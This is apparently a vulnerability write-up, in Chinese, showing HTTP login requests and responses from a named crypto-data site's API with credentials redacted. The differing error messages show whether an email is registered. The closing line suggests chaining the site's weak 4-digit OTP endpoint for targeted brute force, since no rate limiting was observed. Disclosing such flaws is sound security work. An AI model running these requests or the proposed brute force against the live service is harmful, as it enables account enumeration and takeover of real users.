# ---- 实测报文（凭据已脱敏） ----

# 1) 已注册邮箱 + 错误口令
POST /coin-community/api/user/login HTTP/1.1
Host: fapi.coinglass.com
Content-Type: application/x-www-form-urlencoded

mailAddress=<KNOWN_REGISTERED_EMAIL>&password=<WRONG_PASSWORD>
->
HTTP/1.1 200
{"code":"40001","msg":"Bad username or password","success":false}

# 2) 未注册邮箱 + 任意口令
POST /coin-community/api/user/login HTTP/1.1
Host: fapi.coinglass.com
Content-Type: application/x-www-form-urlencoded

mailAddress=<RANDOM_UNREGISTERED_EMAIL>&password=<WRONG_PASSWORD>
->
HTTP/1.1 200
{"code":"40001","msg":"user does not exist","success":false}

# 3) 阳性对照：已注册邮箱 + 正确口令（证明账号真实存在）
POST /coin-community/api/user/login HTTP/1.1
Host: fapi.coinglass.com
Content-Type: application/x-www-form-urlencoded

mailAddress=<KNOWN_REGISTERED_EMAIL>&password=<CORRECT_PASSWORD>
->
HTTP/1.1 200
{"code":"0","data":{"id":<UID>,"mailAddress":"<KNOWN_REGISTERED_EMAIL>", ...}}

# ---- 判据汇总 ----
#   已注册   : code=40001, msg="Bad username or password"
#   未注册   : code=40001, msg="user does not exist"
#   登录成功 : code=0, data.id 有值
#   两种情况 HTTP 状态码与业务 code 完全一致，oracle 仅体现在 msg 文案上。

# ---- 边界 ----
#   · 邮箱字面串匹配：点变体（a.b@x → ab@x）回 "user does not exist"
#   · 手机号/第三方注册账号未绑定邮箱时同样回 "user does not exist"，不能反证用户不存在
#   · 未观察到验证码/频率限制；后续可接 send/code 的 4 位弱 OTP（每次挑战 4 次猜测、约 90s 一次发码）做定向暴破